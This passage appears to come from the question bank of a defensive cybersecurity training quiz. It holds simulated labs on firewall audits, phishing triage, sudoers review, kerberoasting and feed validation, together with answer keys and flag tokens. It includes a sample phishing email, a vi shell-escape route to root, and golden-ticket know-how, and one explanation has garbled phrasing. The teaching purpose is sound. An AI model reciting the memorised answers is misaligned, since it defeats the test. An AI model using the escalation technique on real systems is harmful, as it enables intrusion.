:FORWARD DROP [0:0]
-A FORWARD -m state --state ESTABLISHED,RELATED -j ACCEPT
-A FORWARD -p tcp -s 10.44.0.0/24 -d 10.66.5.11 --dport 443 -m comment --comment "app subnet to payments api" -j ACCEPT
-A FORWARD -p tcp -s 10.44.0.0/24 -d 10.66.5.12 --dport 5432 -m comment --comment "reporting db read replica (decommission pending CHG-8871)" -j ACCEPT
-A FORWARD -s 10.66.9.0/24 -d 0.0.0.0/0 -m comment --comment "guest wifi: TEMP allow-all while captive portal was broken (2022)" -j ACCEPT
-A FORWARD -p tcp -s 10.44.7.0/24 -d 10.66.5.20 --dport 22 -m comment --comment "ops jumphost ssh to monitoring" -j ACCEPT
COMMIT
`,
            "/home/neteng/audit-scope.md": `Quarterly recert — DMZ forwarding rules
Goal: identify the rule granting the broadest, least-justified access
(compare source/destination/port scopes against the comments and history).
Per-rule hit counters available from the console:
  run: iptables -L FORWARD -n -v --line-numbers
Findings are recorded by the security architect in
/opt/fw-audit/remediation-plan.md (it holds the recert token).
`,
            "/home/neteng/audit-notes.txt": `Working notes:
- ESTABLISHED,RELATED: standard, keep
- payments-api 443 rule: scoped subnet, justified, keep
- reporting db 5432 rule: broad port, but /24 source and decommission pending
- ops ssh rule: scoped by jumphost subnet, keep
- guest-wifi rule from 2022 marked TEMP: candidate for removal — check counters
`,
            "/var/log/fw/ipt-drop-stats.txt": `monthly counters per rule (pkts / bytes)
rule 1 (EST/REL)      : 41M pkts
rule 2 (payments 443) : 1.2M pkts
rule 3 (db 5432)      : 9k pkts
rule 4 (ops ssh)      : 3k pkts
rule 5 (guest any)    : 88M pkts / 210 GB  <- includes direct-to-internet guest traffic
`,
            "/opt/fw-audit/remediation-plan.md": `DMZ RULESET REMEDIATION PLAN — recert 2024-11 (draft for change board)
1. REMOVE the guest-wifi allow-all: source 10.66.9.0/24, destination
   0.0.0.0/0, any protocol. It was a 2022 'temporary' fix; guests must use
   the portal VLAN with the egress proxy only. Broadest rule in the ruleset
   (any proto, any destination, /24 source, 88M pkts).
2. Tighten the reporting-db rule to the CHG-8871 decommission date.
3. Keep rules 2 and 4 with annual review.
Recert token for the platform record: rtd{weakest_rule_removed}
`,
          },
          commands: {
            "iptables -L FORWARD -n -v --line-numbers": `Chain FORWARD (policy DROP)
num   pkts bytes target prot opt source          destination
1     41M  98G   ACCEPT all  --  0.0.0.0/0       0.0.0.0/0     state RELATED,ESTABLISHED
2     1.2M 2.9G  ACCEPT tcp  --  10.44.0.0/24    10.66.5.11    tcp dpt:443
3     9k   44M   ACCEPT tcp  --  10.44.0.0/24    10.66.5.12    tcp dpt:5432
4     3k   1.1M  ACCEPT tcp  --  10.44.7.0/24    10.66.5.20    tcp dpt:22
5     88M  210G  ACCEPT all  --  10.66.9.0/24    0.0.0.0/0
`,
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{weakest_rule_removed}"],
        explain:
          "Rule 5 — the 2022 'TEMP' guest-wifi entry — is the weakest by every axis: any protocol, any destination, a /24 source, and 88M packets of usage. Every other rule is scoped to a host and port with a business justification. The remediation plan documents its removal and carries the recert token.",
      },
    },
    // ---- Q46 timestomping ----
    {
      idx: 46,
      type: "mcq",
      domain: "Forensics & Triage",
      points: 10,
      prompt:
        "For a stager file on an NTFS volume: $STANDARD_INFORMATION write time = 2022-03-15 (the OS was installed 2023-09); $FILE_NAME timestamps = 2024-11-03 02:14; the USN journal shows creation at 02:14. What is the correct interpretation?",
      options: [
        "The file was created in 2022 — $STANDARD_INFORMATION is the authoritative record",
        "The binary was timestomped: $SI was set to a fake past date, while $FN and the USN record preserve the true creation window",
        "The system clock was wrong in 2022 and later corrected",
        "The MFT entry is corrupt and the timestamps are unreliable",
      ],
      answer: { type: "mcq", idx: 1, explain: "$SI timestamps are user-modifiable through ordinary file APIs — exactly what timestomping tools overwrite — while $FILE_NAME timestamps are maintained by the filesystem itself and the USN journal records the real create. An $SI date that predates the OS install, contradicted by $FN and USN, is a textbook timestomping signature. The forensic timeline anchors on the $FN/USN window." },
    },
    // ---- Q47 compensating controls multi ----
    {
      idx: 47,
      type: "multi",
      domain: "Vulnerability Management",
      points: 10,
      prompt:
        "A critical vulnerability in an appliance cannot be patched for six weeks (vendor fix pending). Which THREE are legitimate compensating controls for the risk register entry?",
      options: [
        "Deferring patch action to the next quarterly change window and noting the intention in the register",
        "Deploying a WAF/IPS virtual patch with signatures specific to the known exploit chain",
        "Collecting a signed risk acceptance from the business owner, filed with the finding",
        "Isolating the vulnerable service into a segmented zone reachable only through an authenticated reverse proxy",
        "Adding targeted detection use cases and heightened monitoring for exploitation attempts against the service",
      ],
      answer: {
        type: "multi",
        idxs: [1, 3, 4],
        explain:
          "Compensating controls actively reduce exploitability or detectability: virtual patching blocks known exploit patterns, segmentation shrinks the reachable attack surface, and targeted monitoring shortens exploitation-to-detection time. A deferral note and a signed risk acceptance document risk — neither reduces it — and both belong in the register only as record-keeping alongside real controls.",
      },
    },
    // ---- Q48 purple tooling ----
    {
      idx: 48,
      type: "mcq",
      domain: "Purple Feedback Loops",
      points: 10,
      prompt:
        "You need to validate ONE newly deployed detection for T1562.001 (Impair Defenses: clearing the Windows event log via wevtutil) on a handful of hosts, atomically and quickly. Which tool fits best?",
      options: [
        "Atomic Red Team — run the single atomic test mapped to the technique on chosen hosts",
        "MITRE Caldera — launch a full automated adversary-emulation campaign",
        "BloodHound — map the Active Directory attack paths",
        "Sysmon — collect richer telemetry and wait for real adversaries",
      ],
      answer: { type: "mcq", idx: 0, explain: "Atomic Red Team is built for exactly this: small, mapped, per-technique tests you can point at specific hosts to exercise one detection. Caldera chains multiple techniques into a campaign (heavier and noisier than the question needs), BloodHound maps AD relationships rather than testing detections, and Sysmon is a telemetry source, not a testing tool." },
    },
    // ---- Q49 scenario: sudoers audit ----
    {
      idx: 49,
      type: "scenario",
      domain: "System Hardening",
      points: 20,
      prompt: "HANDS-ON — audit the sudoers file for the direct privilege-escalation path.",
      scenario: {
        brief:
          "You are auditing sudoers entries before a compliance sign-off. The file grants four operators constrained commands. One of the entries yields an interactive root shell far more directly than the others.",
        artifacts: [
          {
            name: "/etc/sudoers.d/ops (excerpt)",
            body: `Cmnd_Alias MAINT = /usr/bin/systemctl restart nginx, /usr/bin/apt-get update
jdoe    ALL=(root) NOPASSWD: /usr/bin/vi /etc/nginx/app.conf
pryce   ALL=(root) NOPASSWD: /usr/bin/find /var/log -mtime +30 -delete
sandoval ALL=(root) NOPASSWD: /bin/tar -czf /backups/daily.tar.gz /var/www
wchan   ALL=(root) NOPASSWD: MAINT`,
          },
        ],
        task:
          "Identify the entry that grants the most direct interactive root shell, and select the correct explanation of the mechanism.",
        format: "One option below.",
      },
      options: [
        "jdoe — vi on a root-owned config: vi runs as root, and :!sh inside the editor spawns a root shell regardless of the pinned file argument",
        "pryce — the find command runs as root and can enumerate any directory",
        "sandoval — tar archives the web root, exposing readable copies of secrets",
        "wchan — apt-get update downloads and executes arbitrary packages as root",
      ],
      answer: { type: "mcq", idx: 0, explain: "vi (and any editor with shell escape) turns 'edit one file as root' into 'run anything as root' via :!sh — the pinned filename argument does not help. The other entries are argument-pinned against their classic abuse: find's args are fixed (no -exec), tar's destination is fixed (no wildcard injection), and apt-get update only refreshes indexes (it does not execute packages)." },
    },
    // ---- Q50 per-rule precision ----
    {
      idx: 50,
      type: "mcq",
      domain: "SOC Engineering",
      points: 10,
      prompt:
        "Dashboard: 2,140 alerts/day, 96.7% closed benign, median triage 9 minutes. One rule (R-77) generated 610 of those alerts; every R-77 closure this quarter was benign. Which review identifies and drives the fix?",
      options: [
        "Total daily alert volume trending — the master KPI",
        "Per-rule precision / per-rule false-positive rate review, which isolates R-77 at essentially zero precision for targeted tuning",
        "Fleet-wide mean time to detect — the global latency metric",
        "Analyst shift headcount versus alert throughput",
      ],
      answer: { type: "mcq", idx: 1, explain: "Aggregates hide rule-level disease: R-77 alone contributes ~29% of daily volume at zero precision. Per-rule precision (true positives / total firings) is the metric that surfaces exactly which detections to enrich, retune, or retire. Volume and MTTD tell you that something is wrong; per-rule precision tells you what and where." },
    },
    // ---- Q51 immutable backups ----
    {
      idx: 51,
      type: "mcq",
      domain: "Incident Response",
      points: 10,
      prompt:
        "Ransomware encrypted the file servers AND the network-attached, domain-joined backup repository. The organization still recovered fully within days. What capability saved them?",
      options: [
        "Nightly incrementals to the same domain-joined NAS the encryptor could reach",
        "An immutable, object-locked backup copy in a separate storage account with different credentials, and restores that had been regularly tested",
        "Tape media left mounted in the autoloader for faster weekly restores",
        "Antivirus quarantining the encryptor process in time",
      ],
      answer: { type: "mcq", idx: 1, explain: "Modern ransomware deliberately hunts backups — a domain-joined NAS or mounted tape is reachable and therefore encryptable. What survives is the copy the attacker's credentials cannot alter or delete: immutable/object-locked storage under separate identity, per the 3-2-1-1-0 discipline (3 copies, 2 media, 1 offsite, 1 immutable/offline, 0 errors on restore tests). Untested backups are a hope, not a capability." },
    },
    // ---- Q52 ARP spoofing ----
    {
      idx: 52,
      type: "mcq",
      domain: "Network Defense",
      points: 10,
      prompt:
        "On the switched access network, an attacker in the open-plan office poisons ARP to position themselves as the default gateway for a victim VLAN. Which switch feature set actually mitigates this?",
      options: [
        "802.1X port authentication for all endpoints",
        "DHCP snooping to build a trusted IP-to-MAC binding table, combined with Dynamic ARP Inspection that drops ARP replies inconsistent with that table",
        "BPDU guard on all access ports",
        "Storm control thresholds for broadcast traffic",
      ],
      answer: { type: "mcq", idx: 1, explain: "Dynamic ARP Inspection validates ARP packets against the DHCP-snooping binding table — a gratuitous ARP claiming the gateway's IP with the attacker's MAC fails the check and is dropped. 802.1X authenticates who connects but not what ARP they later send; BPDU guard is a spanning-tree protection; storm control rate-limits floods without stopping a low-rate MITM." },
    },
    // ---- Q53 sshd first-match ----
    {
      idx: 53,
      type: "mcq",
      domain: "System Hardening",
      points: 10,
      prompt:
        "An internet-facing server's sshd_config reads:\n\nPort 22\nPasswordAuthentication no\nPubkeyAuthentication yes\n# --- appended by a legacy hardening script below ---\nPasswordAuthentication yes\nKbdInteractiveAuthentication no\n\nEffective behavior after 'sshd -t' passes and the service reloads?",
      options: [
        "Password authentication is DISABLED — sshd_config applies the first value obtained per keyword, so the appended 'yes' is silently ignored",
        "Password authentication is ENABLED — the last matching line wins, as in most Unix configs",
        "sshd refuses to start: duplicate keywords are a configuration error",
        "Password authentication is enabled only for root logins",
      ],
      answer: { type: "mcq", idx: 0, explain: "sshd_config is first-match-wins — the man page is explicit that only the first obtained value per keyword is used, unlike most configs where later lines override. The appended 'yes' is dead text that a config review could easily mistake for active policy. Verify with 'sshd -T' (effective config) rather than reading the file top-to-bottom expecting override semantics." },
    },
    // ---- Q54 retention tiering ----
    {
      idx: 54,
      type: "mcq",
      domain: "SIEM & Detection Pipelines",
      points: 10,
      prompt:
        "Requirements: 30 days of hot, interactive search for SOC operations; 400 days of data retained and searchable-on-restore for audit; minimize cost. Which design is correct?",
      options: [
        "Keep all 400 days in the hot tier — simplicity beats cost",
        "Hot tier 30 days for daily operations, then age out to cheap object storage (searchable via restore/rehydration) holding data through 400 days",
        "Hot tier 30 days, then delete everything — auditors accept raw backups are not searchable",
        "Keep 400 days hot but disable indexing on data older than 30 days",
      ],
      answer: { type: "mcq", idx: 1, explain: "Tiering matches storage class to access pattern: interactive search needs the expensive hot index, audit retention does not — object storage with rehydration on demand meets 'searchable-on-restore' at a fraction of the cost. Deleting after 30 days fails the retention requirement outright, and 'hot but unindexed' is the worst of both worlds (hot-tier cost with no search speed)." },
    },
    // ---- Q55 PRACTICAL phishing maildir ----
    {
      idx: 55,
      type: "practical",
      domain: "Email & Identity Defense",
      points: 30,
      prompt: "PRACTICAL LAB — triage the quarantined phishing mail and find the abuse ticket.",
      practical: {
        brief:
          "A credential-phishing wave hit the finance department overnight and the gateway quarantined the original message in a maildir on mailgw-01. You are the mail admin on duty. The abuse desk files exactly one ticket per campaign, keyed by the original message's Message-ID.",
        task:
          "Triage the quarantined .eml, establish the sender infrastructure and kit landing domain, then recover the triage token from the matching abuse ticket.",
        format: "rtd{snake_case_words}",
        env: {
          host: "mailgw-01",
          user: "mailadmin",
          os: "Debian 12",
          motd: "Mail gateway — phish triage console (quarantine maildir)",
          files: {
            "/home/mailadmin/mail/new/1731582000.V91Ic2m4.mailgw-01.eml": `Return-Path: <bounce@mailer.nordwind-l0gistics.example>
Delivered-To: c.eberts@nordwind-logistics.example
Received: from vps-77.dsink.example (198.51.100.77) by mailgw-01.nordwind-logistics.example with ESMTP id Q1z9
Received: from mailer.nordwind-l0gistics.example (198.51.100.77) by vps-77.dsink.example
From: "Nordwind IT Helpdesk" <it-support@nordwind-l0gistics.example>
To: c.eberts@nordwind-logistics.example
Subject: Action required: mailbox storage limit - verify within 24h
Message-ID: <AP85C9-73D1-4269@mailer.nordwind-l0gistics.example>
Date: Thu, 14 Nov 2024 08:12:44 +0100
Authentication-Results: mailgw-01.nordwind-logistics.example;
  spf=pass (sender IP is 198.51.100.77) smtp.mailfrom=nordwind-l0gistics.example;
  dkim=none; dmarc=fail (p=quarantine) header.from=nordwind-logistics.example
MIME-Version: 1.0
Content-Type: text/html

<html><body>
<p>Dear colleague,<br>your mailbox will be locked in 24 hours. Verify immediately:</p>
<a href="https://portal-verify.sso-login-suit.example/nt?id=AP85C9">Keep my mailbox</a>
<!-- kit: NT-Phish-Kit v4 · redirect chain: cdn-1.sso-login-suit.example -->
</body></html>
`,
            "/home/mailadmin/maildir-quarantine/README.txt": `Quarantine maildir — original .eml kept verbatim (headers unmodified).
The abuse desk files one ticket per campaign; tickets reference the original
Message-ID. Parsing cheatsheet: /home/mailadmin/notes/eml-parsing-cheatsheet.md
`,
            "/home/mailadmin/notes/eml-parsing-cheatsheet.md": `Header triage order:
  1. Return-Path (envelope sender)
  2. earliest (bottom-most) Received — the true injector
  3. From vs Return-Path mismatch — lookalike check
  4. Authentication-Results — spf/dkim/dmarc evaluate the ENVELOPE/d= domain,
     not the display name
  5. bait links in the body (landing + redirect chain)
DNS policy records for our domains can be pulled live:
  dig txt nordwind-logistics.example
Abuse tickets live in /home/mailadmin/abuse/ and are keyed by the phishing
mail's Message-ID (grep works well).
`,
            "/home/mailadmin/abuse/ticket-4417.md": `ABUSE TICKET 4417 — credential phishing campaign (finance dept)
Referenced Message-ID: <AP85C9-73D1-4269@mailer.nordwind-l0gistics.example>
Lookalike domain: nordwind-l0gistics.example (zero instead of 'o'),
  registered 2024-11-12 via bulk registrar.
Kit landing: portal-verify.sso-login-suit.example -> cdn-1.sso-login-suit.example
  (credential drop endpoint).
Sender infra: vps-77.dsink.example (198.51.100.77).
Victims: 6 (credentials reset). SPF 'pass' is for the attacker's own lookalike.
Triage token for the platform record: rtd{phish_kit_traced}
`,
            "/home/mailadmin/mail/cur/1731578000.V21Ib9x2.mailgw-02.eml": `Return-Path: <news@nordwind-logistics.example>
From: "Nordwind Newsroom" <news@nordwind-logistics.example>
Subject: November all-hands recap
Authentication-Results: mailgw-01.nordwind-logistics.example;
  spf=pass smtp.mailfrom=nordwind-logistics.example;
  dkim=pass (d=nordwind-logistics.example);
  dmarc=pass (p=reject) header.from=nordwind-logistics.example
`,
          },
          commands: {
            "dig txt nordwind-logistics.example": `;; ANSWER SECTION:
nordwind-logistics.example. 3600 IN TXT "v=DMARC1; p=reject; rua=mailto:dmarc-agg@nordwind-logistics.example"
nordwind-logistics.example. 3600 IN TXT "v=spf1 include:_spf.nordwind-logistics.example -all"
;; NOTE: the quarantined phish failed alignment — both spf and dkim were
;; evaluated against the lookalike/attacker domain, not ours.
`,
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{phish_kit_traced}"],
        explain:
          "The .eml shows the full chain: envelope and From on the lookalike nordwind-l0gistics.example, injection from vps-77.dsink.example (198.51.100.77), DMARC failing on alignment, and the kit landing page at portal-verify.sso-login-suit.example with its redirect. The abuse desk keys tickets by Message-ID — grepping the abuse directory for the message's ID lands on ticket 4417 and the triage token.",
      },
    },
    // ---- Q56 Admiralty grading ----
    {
      idx: 56,
      type: "mcq",
      domain: "Threat Intelligence",
      points: 10,
      prompt:
        "A partner report states: 'Source reliability B; information credibility 2; attribution assessed with moderate confidence.' Using the Admiralty (NATO) grading system, what does this tell you?",
      options: [
        "The source is completely reliable and the information is confirmed",
        "The source is usually reliable and the information is probably true — with attribution confidence stated separately, as it should be",
        "The source is unreliable and the information is probably false",
        "Credibility 2 means the information has been confirmed by two independent sources",
      ],
      answer: { type: "mcq", idx: 1, explain: "Admiralty grading separates source reliability (A–F; B = usually reliable) from information credibility (1–6; 2 = probably true) — they are independent axes, so 'B2' is a moderately trustworthy source with probably-true information, not confirmation by two sources. Analytic confidence (moderate) is a separate scale about the judgment itself, which is exactly why it is stated separately for attribution claims." },
    },
    // ---- Q57 tier-0 multi ----
    {
      idx: 57,
      type: "multi",
      domain: "Email & Identity Defense",
      points: 10,
      prompt:
        "You are redesigning protection for tier-0 assets (domain controllers, identity systems, admin accounts). Which THREE controls are core to the tier-0 model?",
      options: [
        "Enforce phishing-resistant MFA (FIDO2/cert-based) for every tier-0 account",
        "Rotate tier-0 passwords every 90 days instead of deploying MFA",
        "Keep a standing Domain Admin session on the helpdesk jump host so operators respond faster",
        "Require privileged access workstations (PAWs) — dedicated, hardened hosts — for all tier-0 administration",
        "Alert on directory-replication (DCSync-style) requests against domain controllers from non-DC sources",
      ],
      answer: {
        type: "multi",
        idxs: [0, 3, 4],
        explain:
          "Tier-0 defense is about the credential path to the domain: phishing-resistant MFA blocks the credential-theft front door, PAWs break the workstation-com compromise -> admin credential chain, and DCSync-replication alerting catches the classic misticket extraction from endpoints. Password rotation without MFA is 2003-era hygiene, and standing DA sessions on a shared jump host are the exact anti-pattern the tier model exists to kill.",
      },
    },
    // ---- Q58 SBOM transitive ----
    {
      idx: 58,
      type: "mcq",
      domain: "Vulnerability Management",
      points: 10,
      prompt:
        "Your SCA tool flags a known-vulnerable transitive dependency (pulled in three levels deep by an internal framework). The vulnerable code path exists in the library but your application never calls it. What is the correct handling?",
      options: [
        "Ignore it — transitive dependencies with unused code paths are never exploitable",
        "Take the service offline immediately until the framework is replaced",
        "Record the finding in the SBOM with a documented reachability analysis, and drive the fix through the direct dependency (framework upgrade that bumps the transitive pin) on the normal track for its risk tier",
        "Wait for the transitive package maintainer to patch and re-check next year",
      ],
      answer: { type: "mcq", idx: 2, explain: "'Not called today' lowers but does not eliminate risk — dependency trees shift and indirect calls appear with refactors, so the finding stays visible in the SBOM with its reachability status. Because you don't import the transitive package directly, the actionable fix is the framework upgrade that repins it — you own the direct dependency, not the graph below it. Neither panic-shutdown nor indefinite waiting is defensible." },
    },
    // ---- Q59 scenario: IOC sweep ----
    {
      idx: 59,
      type: "scenario",
      domain: "Threat Intelligence",
      points: 20,
      prompt: "HANDS-ON — count the genuinely compromised hosts in the IOC sweep.",
      scenario: {
        brief:
          "The CTI team deployed an indicator set for campaign SILENT-PORTER and swept the fleet. Your update to the incident channel needs the number of hosts showing genuine compromise indicators — one of the sweep hits is expected, benign activity.",
        artifacts: [
          {
            name: "deployed IOC set (campaign SILENT-PORTER)",
            body: `185.243.115.84            C2 redirector (confirmed)
beacon-mx.sp-relay.example  C2 domain (confirmed)
a3f7...9c2 (sha256)         loader implant (confirmed)
10.66.9.21                  (see environment note)`,
          },
          {
            name: "environment note (asset inventory)",
            body: `asset inventory line 44: the authorized vulnerability scanner runs
from 10.66.9.21 and is expected to touch every host weekly.`,
          },
          {
            name: "EDR sweep results (2024-11-14)",
            body: `ws-fin-07    outbound connection to 185.243.115.84:443
ws-hr-02     DNS resolution of beacon-mx.sp-relay.example (3x)
srv-file-01  file hash match a3f7...9c2 in C:\\Windows\\Temp
ws-ops-01    connection to 10.66.9.21:8443 (weekly pattern)
ws-mkt-03    no indicator matches`,
          },
        ],
        task:
          "How many hosts show genuine compromise indicators (excluding expected, benign activity)?",
        format: "The bare integer.",
      },
      answer: {
        type: "input",
        accepted: ["3"],
        explain:
          "ws-fin-07 (C2 IP), ws-hr-02 (C2 domain) and srv-file-01 (implant hash) are genuine hits — three hosts. ws-ops-01's connection is to 10.66.9.21, the authorized scanner noted in the inventory, which is why that indicator carries a caveat: it is expected activity, not compromise. The lesson: deploy IOC sets with environment context or the sweep drowns in scanner noise.",
      },
    },
    // ---- Q60 golden ticket ----
    {
      idx: 60,
      type: "mcq",
      domain: "Email & Identity Defense",
      points: 10,
      prompt:
        "During an IR you find a forged TGT granting domain-admin rights with a 10-year lifetime. No AS-REQ (event 4768) precedes its use. What did the attacker need to forge it, and what invalidates it?",
      options: [
        "The user's plaintext password; invalidated by resetting that user",
        "The krbtgt account's key material (NT hash or AES key); invalidated only by rotating the krbtgt password twice, properly replicated between rotations",
        "The domain CA private key; invalidated by revoking issued certificates",
        "The SYSVOL GMSA password; invalidated by cycling the managed account",
      ],
      answer: { type: "mcq", idx: 1, explain: "A golden ticket is a TGT signed with the krbtgt key — forging requires that key material (typically harvested via DCSync or a DC compromise), and no AS-REQ ever occurs because the attacker mints the ticket offline. Only rotating the krbtgt password invalidates the forged signature, and the rotation must be done twice with replication spacing because the DC accepts tickets signed with the current or previous key." },
    },
    // ---- Q61 deleted process binary ----
    {
      idx: 61,
      type: "mcq",
      domain: "Forensics & Triage",
      points: 10,
      prompt:
        "On a compromised Linux host, ps shows a python3 process (PID 1147) running from a binary the attacker deleted from disk (/home/dev/.sysupd, marked 'deleted'). The process is still functioning. Where can you recover the running binary?",
      options: [
        "From /proc/1147/exe — the kernel keeps the inode alive while the process runs, so copying the link recovers the exact executing file",
        "From /var/log/audit/audit.log, which stores full copies of executed binaries",
        "From ~/.bash_history, which logs every executed command with its binary",
        "From /etc/crontab, which caches executed payloads",
      ],
      answer: { type: "mcq", idx: 0, explain: "/proc/1147/exe is a symlink to the inode of the running executable: unlinking the directory entry does not free the inode while a process holds it open, so 'cp /proc/1147/exe evidence.bin' recovers the live binary (plus /proc/1147/cwd, /proc/1147/cmdline and /proc/1147/maps for context). Audit logs record executions but not binaries, and shell history is attacker-editable — neither is recovery." },
    },
    // ---- Q62 scenario: kerberoasting ----
    {
      idx: 62,
      type: "scenario",
      domain: "Incident Response",
      points: 20,
      prompt: "HANDS-ON — identify the kerberoasted service account.",
      scenario: {
        brief:
          "The DC's Kerberos service-ticket log shows an unusual overnight pattern from a finance workstation. You need the service account name whose tickets were requested, for the credential-reset call.",
        artifacts: [
          {
            name: "Security log — Kerberos Service Ticket Operations (dc-01)",
            body: `02:13:41  4769  Service Name: svc_backup    Ticket Options: 0x40810010  Ticket Encryption: 0x17  Account: CORP\\j.doe      Client: WS-FIN-07
02:13:42  4769  Service Name: svc_backup    Ticket Options: 0x40810010  Ticket Encryption: 0x17  Account: CORP\\j.doe      Client: WS-FIN-07
02:13:43  4769  Service Name: svc_backup    Ticket Options: 0x40810010  Ticket Encryption: 0x17  Account: CORP\\j.doe      Client: WS-FIN-07
02:14:02  4769  Service Name: mssql_svc     Ticket Options: 0x40810000  Ticket Encryption: 0x12  Account: CORP\\svc_monitor  Client: SRV-SQL-01
02:14:07  4769  Service Name: svc_backup    Ticket Options: 0x40810010  Ticket Encryption: 0x17  Account: CORP\\j.doe      Client: WS-FIN-07`,
          },
        ],
        task:
          "Submit the SPN account name whose service tickets were requested with the weak encryption type (0x17 / RC4-HMAC) — the kerberoasting target.",
        format: "The bare account name.",
      },
      answer: {
        type: "input",
        accepted: ["svc_backup"],
        explain:
          "Kerberoasting shows up as 4769 events with RC4-HMAC (etype 0x17) tickets for SPN accounts requested by an ordinary user from a workstation — svc_backup, requested repeatedly by j.doe at 02:13. The mssql_svc request is AES (0x12) from a monitoring service on the SQL host: normal pattern. Reset svc_backup (to a long, random secret) and hunt what used the cracked ticket.",
      },
    },
    // ---- Q63 replay validation ----
    {
      idx: 63,
      type: "mcq",
      domain: "Purple Feedback Loops",
      points: 10,
      prompt:
        "Before a parser upgrade ships, the detection team replays a quarter of REAL captured telemetry (proxy + Sysmon exports) through the staging pipeline. Why is replay preferred over generating synthetic test events?",
      options: [
        "Replay is faster than authoring synthetic events for every rule",
        "Real captures preserve encoding quirks, malformed inputs, clock skew and event ordering that synthetic data omits — catching parser and enrichment regressions that clean fixtures never would",
        "Synthetic data cannot represent ATT&CK techniques",
        "Replay guarantees the new pipeline has zero false positives in production",
      ],
      answer: { type: "mcq", idx: 1, explain: "Pipelines break on the ugly edge cases: odd encodings, truncated lines, out-of-order timestamps, timezone drift. Real captures carry all of it, so replaying them is regression testing against production's true distribution. Synthetic events are still valuable for known-bad logic tests — but they only test what the author imagined, and replay guarantees nothing about production FP rates." },
    },
    // ---- Q64 case record ----
    {
      idx: 64,
      type: "mcq",
      domain: "SOC Engineering",
      points: 10,
      prompt:
        "An incident case is heading to legal review. What does a defensible incident record contain?",
      options: [
        "A chronological log of analyst and responder actions with UTC timestamps, evidence references with hash values, and documented decision rationale for each escalation or closure",
        "A narrative summary written from memory after the case closes — cleaner than raw notes",
        "Screenshots of the SIEM pasted into a document, ordered as the analyst remembers them",
        "The original alert emails forwarded to legal with a one-line cover note",
      ],
      answer: { type: "mcq", idx: 0, explain: "Defensibility rests on contemporaneous, timestamped records: who did what, when (UTC to avoid timezone disputes), against which evidence (identified by hash), and why. Post-hoc narratives and unanchored screenshots are hearsay-adjacent and unfalsifiable; forwarded emails fragment the record. Write the record as you go — reconstruction after closure is how timelines contradict themselves." },
    },
    // ---- Q65 PRACTICAL intel feed validation ----
    {
      idx: 65,
      type: "practical",
      domain: "Threat Intelligence",
      points: 30,
      prompt: "PRACTICAL LAB — validate the re-listed feed entry against the IOC corpus.",
      practical: {
        brief:
          "A partner feed has re-listed an indicator your team retired months ago, now claiming attribution to campaign SILENT-PORTER. Your QA process requires validating incoming entries against the local corpus before they reach production blocklists. The supporting bundle lives on the intel gateway.",
        task:
          "Validate the incoming feed entry on intel-ws-01 against the IOC corpus and the gateway bundle, then recover the validation token from the gateway's validation log.",
        format: "rtd{snake_case_words}",
        env: {
          host: "intel-ws-01",
          user: "intanalyst",
          os: "Ubuntu 22.04",
          motd: "CTI validation console — feed QA",
          files: {
            "/home/intanalyst/feeds/README.md": `Feed QA — validate incoming entries BEFORE they reach production blocklists.
1. Read incoming-entry.json — the entry claims attribution to campaign SILENT-PORTER.
2. Cross-check the local corpus: /opt/intel/iocs/ (campaign corpus + retired list).
3. The feed bundle backing the entry is on the gateway:
     ssh intel@intel-gw-01   (bundles live in /home/intel/bundles/)
4. Quick local indicator lookups:  ioc lookup <value>
`,
            "/home/intanalyst/feeds/incoming-entry.json": `{
  "type": "indicator",
  "name": "mail-relay-cdn.example",
  "pattern": "[domain-name:value = 'mail-relay-cdn.example']",
  "labels": ["malicious-activity", "attribution:SILENT-PORTER"],
  "confidence": 60,
  "source": "partner-feed-7",
  "bundle_ref": "bundle-2024-44"
}`,
            "/opt/intel/iocs/campaign-silent-porter.csv": `indicator,type,first_seen,last_seen,note
198.51.100.201,ip,2024-03-02,2024-09-14,staging VPS
203.0.113.54,ip,2024-03-02,2024-09-14,cred-drop host
beacon-mx.silent-porter.example,domain,2024-04-11,2024-09-14,C2
d3f5c8a91b,sha256,2024-04-11,2024-09-14,loader`,
            "/opt/intel/iocs/aged-indicators.txt": `RETIRED (do not re-add without re-validation):
- 192.0.2.130      retired 2024-05 (reallocated to CDN customer; FP storm)
- mail-relay-cdn.example   retired 2024-06 (domain sold; now a bulk-mail relay)
`,
            "/home/intanalyst/feeds/qa-checklist.md": `QA checklist for feed entries:
 (1) duplicate / retired-indicator check against the local corpus
 (2) attribution evidence in the referenced bundle
 (3) corroborating infrastructure overlap (NS, registrar, passive DNS)
Record the outcome in the validation log on the gateway.
`,
          },
          commands: {
            "ioc lookup": `ioc lookup — local corpus search (intel-ws-01)
usage: ioc lookup <value>
  mail-relay-cdn.example -> aged-indicators.txt: RETIRED 2024-06 (domain sold)
  (no direct hit in the campaign corpus — check the gateway bundle for evidence)
`,
          },
          systems: [
            {
              host: "intel-gw-01",
              user: "intel",
              os: "Ubuntu 22.04",
              motd: "intel-gw-01 — feed bundle gateway",
              files: {
                "/home/intel/bundles/index.txt": `bundle-2024-43.json   processed
bundle-2024-44.json   pending validation (referenced by partner-feed-7 entry)
`,
                "/home/intel/bundles/bundle-2024-44.json": `{
  "bundle_id": "bundle-2024-44",
  "partner": "partner-feed-7",
  "indicators": [
    {"domain": "mail-relay-cdn.example", "first_seen": "2024-02-10", "note": "spam relay"},
    {"ip": "198.51.100.201", "note": "same VPS as campaign staging (overlap)"},
    {"ns": "ns1.silent-porter-dns.example", "note": "shared nameserver with beacon-mx"}
  ],
  "evidence": "domain re-registered 2024-06-20 via the same registrar and
    nameserver used by SILENT-PORTER infrastructure; historical passive DNS
    ties mail-relay-cdn.example to 198.51.100.201 (the campaign staging VPS)."
}`,
                "/home/intel/bundles/validation-log.md": `VALIDATION LOG — bundle-2024-44 / entry mail-relay-cdn.example
Status: VERIFIED for re-listing with attribution SILENT-PORTER.
Reasoning: retired as FP in June after the domain sale, but the bundle shows
re-registration through the campaign registrar + a shared nameserver + a
passive-DNS tie to the campaign staging VPS (198.51.100.201). Confidence
raised to high for the attribution label; recommended action: monitor-only.
Validation token for the platform record: rtd{feed_entry_verified}
`,
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{feed_entry_verified}"],
        explain:
          "The entry re-lists a domain retired in June (found in aged-indicators.txt / ioc lookup), so QA requires the bundle evidence: on intel-gw-01, bundle-2024-44 shows the domain was re-registered via the campaign registrar and nameserver with passive-DNS ties to the staging VPS — validating the attribution. The gateway's validation log records the verdict and the validation token.",
      },
    },
    // ---- Q66 restore timing ----
    {
      idx: 66,
